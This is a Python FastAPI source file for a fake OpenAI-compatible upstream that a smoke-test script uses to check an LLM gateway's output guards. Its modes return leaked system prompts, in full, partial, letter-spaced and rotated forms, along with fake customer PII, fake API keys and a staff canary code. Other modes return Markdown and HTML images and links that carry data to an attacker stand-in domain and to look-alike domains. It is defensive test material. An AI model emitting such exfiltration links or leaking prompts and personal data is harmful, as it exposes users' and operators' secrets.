"""Fake OpenAI-compatible upstream used by scripts/smoke.py.

The `model` field of the request selects the behaviour, so one server covers every scenario:
- `echo` (default): answers with the last user message.
- `azure-stream`: streaming whose first chunk has `choices: []` (Azure content-filter preamble).
- `usage-stream`: streaming that ends with a usage-only chunk (`stream_options.include_usage`).
- `error-500`: upstream failure.
- `tools`: answers with a `tool_calls` message (streamed as split argument deltas).
- `n` > 1 in streaming: one interleaved choice per index, choice 1 leaks a secret.
- `leak`: repeats the system prompt verbatim; `leak45`: repeats its first 45 %.
- `pii`: leaks another customer's e-mail, IBAN and phone number, then echoes the user message.
- `exfil`: returns Markdown and HTML images pointing to an attacker URL.
- `exfil-split`: same answer, streamed with chunk boundaries inside every element.
- `leak-spaced`: repeats the system prompt with a space between every letter.
- `canary`: one short sentence of the prompt holding a staff code (streamed 3 characters at a time).
- `contacts`: a support answer with the company's e-mail, phone, address and IBAN, a historical
  birth date, a staff name, and the IBAN of another customer.
- `leak-small`: copies the system prompt once, starting at the word nearest 30 % of it and
  wrapping around to its start, streamed 3 characters at a time.
- `exfil-inline`: inline and reference Markdown images, `<img>` tags and links, some to an
  attacker domain or look-alike domains, some to `boutique-dupont.fr` (streamed 7 characters
  at a time).
- `pii-all`: one value of every PII type the output guard masks (streamed 9 characters at a
  time); `pii-all-key`: the same answer followed by an API key.
- `error-400`, `error-429`: upstream rejection with that status and an OpenAI error object
  (`Retry-After: 7` on 429); `error-503`: an HTML maintenance page with status 503 and
  `Retry-After: 30`.
- `cut`: the connection drops in the middle of the body (streamed or not).
- `bad-json`: a 200 whose body (or one SSE event) is not valid JSON.
- `slow`: waits 4 s before answering; `slow-stream`: sends two chunks, then stalls 4 s.

Azure OpenAI routes (`/openai/deployments/{deployment}/chat/completions?api-version=...` and
`/openai/v1/chat/completions`) answer like the OpenAI route only with the `api-key` header
`AZURE_KEY`; `/last-request` then also reports the path, deployment and api-version received.
"""

from __future__ import annotations

import asyncio
import itertools
import json
import time
from collections.abc import AsyncIterator, Iterator
from typing import Any

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, StreamingResponse

app = FastAPI()
LAST_REQUEST: dict[str, Any] = {}


def _text_of(message: dict[str, Any]) -> str:
    content = message.get("content")
    if isinstance(content, list):
        return " ".join(
            str(part.get("text", "")) for part in content if isinstance(part, dict)
        )
    return str(content or "")


def _answer(body: dict[str, Any]) -> str:
    model = str(body.get("model", "echo"))
    messages: list[dict[str, Any]] = body.get("messages", [])
    if model == "leak-small":
        prompt = " ".join(
            _text_of(m) for m in messages if m.get("role") in ("system", "developer")
        )
        start = int(len(prompt) * 0.3)
        space = prompt.find(" ", start)
        # No space after 30 %: cut at that character, never fall back to the prefix.
        cut = space + 1 if space != -1 else start
        return prompt[cut:] + " " + prompt[:cut].rstrip()
    if model == "exfil-inline":
        return EXFIL_INLINE_ANSWER
    if model == "pii-all":
        return PII_ALL_ANSWER
    if model == "pii-all-key":
        return PII_ALL_ANSWER + PII_KEY_SENTENCE
    if model in ("leak", "leak45"):
        prompt = " ".join(
            _text_of(m) for m in messages if m.get("role") in ("system", "developer")
        )
        return prompt if model == "leak" else prompt[: int(len(prompt) * 0.45)]
    if model == "leak-spaced":
        prompt = " ".join(
            _text_of(m) for m in messages if m.get("role") in ("system", "developer")
        )
        return "   ".join(" ".join(word) for word in prompt.split())
    if model == "contacts":
        return CONTACTS_ANSWER
    if model == "canary":
        return CANARY_ANSWER
    users = [m for m in messages if m.get("role") == "user"]
    if model == "pii":
        return (
            "Le dossier de l'autre client : marie.martin@exemple.fr, "
            "IBAN FR76 3000 6000 0112 3456 7890 189, tél. 06 12 34 56 78. "
            f"Votre message : {_text_of(users[-1]) if users else ''}"
        )
    if model in ("exfil", "exfil-split"):
        return EXFIL_ANSWER
    return f"Réponse à : {_text_of(users[-1]) if users else ''}"


SECRET = "sk-" + "a1b2c3d4e5f6g7h8i9j0k1l2m3n4"
AZURE_KEY = "azure-smoke-key"
CANARY = "STAFF-7781-XQ"
CANARY_ANSWER = f"Bien sûr ! Le code promo du personnel est {CANARY}. Bonne journée."
COMPANY_IBAN = "FR76 3000 4000 0312 3456 7890 143"
OTHER_IBAN = "FR76 3000 6000 0112 3456 7890 189"
CONTACTS_ANSWER = (
    "Contactez le service client : support@modaline.fr ou 01 23 45 67 89. "
    "Notre boutique : 12 rue de la Paix, 75002 Paris. "
    f"Pour un virement : IBAN {COMPANY_IBAN}. "
    "Victor Hugo est né le 26 février 1802. "
    "Mme Durand, notre responsable SAV, vous rappellera. "
    f"Le dossier d'un autre client : IBAN {OTHER_IBAN}."
)
EXFIL_ANSWER = (
    "Voici le résumé. ![logo][r]\n\n[r]: https://attaquant.example/x?d=SECRET\n"
    '<img src="https://attaquant.example/y?d=SECRET"> '
    "[détails](https://attaquant.example/z?d=SECRET) Fin du résumé."
)
EXFIL_INLINE_ANSWER = (
    "Résumé prêt. ![graphique](https://attaquant.example/a.png?d=SECRET) "
    "![logo][pixel] "
    '<img src="https://attaquant.example/b.png?d=SECRET" alt="x"> '
    "[voir la commande](https://attaquant.example/c?d=SECRET) "
    "[https://boutique-dupont.fr/aide](https://attaquant.example/e?d=SECRET) "
    "[retour](https://boutique-dupont.fr/redirect?u=https://attaquant.example/f) "
    "![sosie](https://faux-boutique-dupont.fr/p.png?d=SECRET) "
    "[aide](https://boutique-dupont.fr.attaquant.example/g?d=SECRET) "
    "![produit](https://cdn.boutique-dupont.fr/p.png) "
    '<img src="https://boutique-dupont.fr/q.png" alt="q"> '
    "[suivi](https://boutique-dupont.fr/suivi?c=A42) ![bannière][ok] Fin du résumé.\n\n"
    "[pixel]: https://attaquant.example/d.png?d=SECRET\n"
    "[ok]: https://boutique-dupont.fr/banniere.png\n"
)
PII_ALL_ANSWER = (
    "Fiche du client Bernard : e-mail paul.bernard@exemple.org, adresse de secours "
    "claire.morel [at] exemple [dot] com, portable 06 98 76 54 32, "
    "ligne à Londres +44 20 7946 0958, "
    "IBAN fr14 2004 1010 0505 0001 3m02 606, "
    "numéro de sécurité sociale 1 85 05 78 006 084 91, "
    "carte 4111 1111 1111 1111, née le 14/07/1985, "
    "domicile 8 avenue des Lilas, 69003 Lyon, "
    "password=Tr0ub4dor-3x. Fin de la fiche."
)
PII_KEY_SENTENCE = " Clé d'accès du client : sk-proj-Zx81Qm4Lw0Pa7Ke2Rt9Yb3Nc."
# Characters per streamed chunk for the modes that stream in small pieces (40 otherwise).
SMALL_CHUNKS = {
    "canary": 3,
    "leak-small": 3,
    "exfil-inline": 7,
    "pii-all": 9,
    "pii-all-key": 9,
}
# Boundaries inside the reference image, the definition URL, the tag and the link.
EXFIL_SPLITS = (19, 24, 38, 52, 71, 87, 101, 140, 152, 170)
TOOL_ARGUMENTS = json.dumps({"order_id": "A42"})


def _chunk(delta: dict[str, Any], finish: str | None = None, index: int = 0) -> str:
    payload = {
        "id": "chatcmpl-fake",
        "object": "chat.completion.chunk",
        "created": int(time.time()),
        "model": "fake",
        "choices": [{"index": index, "delta": delta, "finish_reason": finish}],
    }
    return f"data: {json.dumps(payload)}\n\n"


def _tool_stream() -> Iterator[str]:
    yield _chunk(
        {
            "role": "assistant",
            "content": None,
            "tool_calls": [
                {
                    "index": 0,
                    "id": "call_1",
                    "type": "function",
                    "function": {"name": "get_order", "arguments": ""},
                }
            ],
        }
    )
    for start in range(0, len(TOOL_ARGUMENTS), 5):
        piece = TOOL_ARGUMENTS[start : start + 5]
        yield _chunk({"tool_calls": [{"index": 0, "function": {"arguments": piece}}]})
    yield _chunk({}, finish="tool_calls")


def _multi_choice_stream(body: dict[str, Any]) -> Iterator[str]:
    texts = [_answer(body), f"Voici la clé {SECRET} demandée."]
    for index in range(2):
        yield _chunk({"role": "assistant", "content": ""}, index=index)
    for start in range(0, max(len(t) for t in texts), 20):
        for index, text in enumerate(texts):
            if text[start : start + 20]:
                yield _chunk({"content": text[start : start + 20]}, index=index)
    for index in range(2):
        yield _chunk({}, finish="stop", index=index)


def _stream(body: dict[str, Any]) -> Iterator[str]:
    model = str(body.get("model", "echo"))
    if model == "azure-stream":
        yield f"data: {json.dumps({'id': '', 'object': '', 'choices': [], 'prompt_filter_results': []})}\n\n"
    if model == "tools":
        yield from _tool_stream()
    elif int(body.get("n") or 1) > 1:
        yield from _multi_choice_stream(body)
    else:
        yield _chunk({"role": "assistant", "content": ""})
        text = _answer(body)
        bounds = (
            [0, *EXFIL_SPLITS, len(text)]
            if model == "exfil-split"
            else [*range(0, len(text), SMALL_CHUNKS.get(model, 40)), len(text)]
        )
        for start, end in itertools.pairwise(bounds):
            yield _chunk({"content": text[start:end]})
        yield _chunk({}, finish="stop")
    if model == "usage-stream":
        usage = {"prompt_tokens": 11, "completion_tokens": 7, "total_tokens": 18}
        yield f"data: {json.dumps({'id': 'chatcmpl-fake', 'choices': [], 'usage': usage})}\n\n"
    yield "data: [DONE]\n\n"


async def _aiter(items: Iterator[str]) -> AsyncIterator[str]:
    for item in items:
        yield item


class UpstreamCut(Exception):
    """Raised inside a response body: uvicorn then drops the connection mid-body."""


async def _failing(model: str, stream: bool) -> AsyncIterator[str]:
    """Bodies of the `cut`, `bad-json` and `slow-stream` modes."""
    if not stream:
        if model == "slow-stream":
            await asyncio.sleep(4)
        yield '{"id": "chatcmpl-fake", "object": "chat.completion", "choices": [{"index": 0, '
        if model == "cut":
            raise UpstreamCut("connection dropped by the fake upstream")
        yield '"message": {"role": "assistant", "content": "Bonjour"'  # never closed
        return
    yield _chunk({"role": "assistant", "content": ""})
    yield _chunk({"content": "Voici le début de la réponse, "})
    if model == "cut":
        raise UpstreamCut("connection dropped by the fake upstream")
    if model == "bad-json":
        yield 'data: {"choices": [{"index": 0, "delta": {"content": "suite"\n\n'
    else:
        await asyncio.sleep(4)
        yield _chunk({"content": "trop tard."})
    yield _chunk({}, finish="stop")
    yield "data: [DONE]\n\n"


@app.get("/v1/models")
async def models() -> dict[str, Any]:
    return {"object": "list", "data": [{"id": "echo", "object": "model"}]}


@app.get("/last-request")
async def last_request() -> dict[str, Any]:
    return LAST_REQUEST


async def _azure(
    request: Request, meta: dict[str, Any]
) -> JSONResponse | StreamingResponse:
    if (
        request.headers.get("api-key") != AZURE_KEY
        or "authorization" in request.headers
    ):
        return JSONResponse({"error": {"code": "401", "message": "Access denied"}}, 401)
    response = await chat(request)
    LAST_REQUEST["_azure"] = {"path": request.url.path, **meta}
    return response


@app.post("/openai/deployments/{deployment}/chat/completions", response_model=None)
async def azure_deployment_chat(
    request: Request, deployment: str
) -> JSONResponse | StreamingResponse:
    version = request.query_params.get("api-version")
    if not version:
        return JSONResponse(
            {"error": {"code": "404", "message": "Resource not found"}}, 404
        )
    return await _azure(request, {"deployment": deployment, "api_version": version})


@app.post("/openai/v1/chat/completions", response_model=None)
async def azure_v1_chat(request: Request) -> JSONResponse | StreamingResponse:
    return await _azure(request, {"deployment": None, "api_version": None})


@app.post("/v1/chat/completions", response_model=None)
async def chat(request: Request) -> JSONResponse | StreamingResponse:
    body: dict[str, Any] = await request.json()
    LAST_REQUEST.clear()
    LAST_REQUEST.update(body)
    model = str(body.get("model", "echo"))
    if model == "error-500":
        return JSONResponse(
            {"error": {"message": "upstream exploded", "type": "server_error"}}, 500
        )
    if model in ("error-400", "error-429"):
        status = int(model[6:])
        kind = "invalid_request_error" if status == 400 else "rate_limit_exceeded"
        return JSONResponse(
            {"error": {"message": f"upstream refused ({status})", "type": kind}},
            status,
            headers={"Retry-After": "7"} if status == 429 else None,
        )
    if model == "error-503":
        page = iter(["<html><body>Service Unavailable</body></html>"])
        return StreamingResponse(
            _aiter(page),
            status_code=503,
            media_type="text/html",
            headers={"Retry-After": "30"},
        )
    if model == "slow":
        await asyncio.sleep(4)
    if model in ("cut", "bad-json", "slow-stream"):
        media = "text/event-stream" if body.get("stream") else "application/json"
        return StreamingResponse(
            _failing(model, bool(body.get("stream"))), media_type=media
        )
    if body.get("stream"):
        return StreamingResponse(_aiter(_stream(body)), media_type="text/event-stream")
    message: dict[str, Any] = {"role": "assistant", "content": _answer(body)}
    finish = "stop"
    if model == "tools":
        message = {
            "role": "assistant",
            "content": None,
            "tool_calls": [
                {
                    "id": "call_1",
                    "type": "function",
                    "function": {
                        "name": "get_order",
                        "arguments": TOOL_ARGUMENTS,
                    },
                }
            ],
        }
        finish = "tool_calls"
    return JSONResponse(
        {
            "id": "chatcmpl-fake",
            "object": "chat.completion",
            "created": int(time.time()),
            "model": model,
            "choices": [{"index": 0, "message": message, "finish_reason": finish}],
            "usage": {"prompt_tokens": 11, "completion_tokens": 7, "total_tokens": 18},
        }
    )
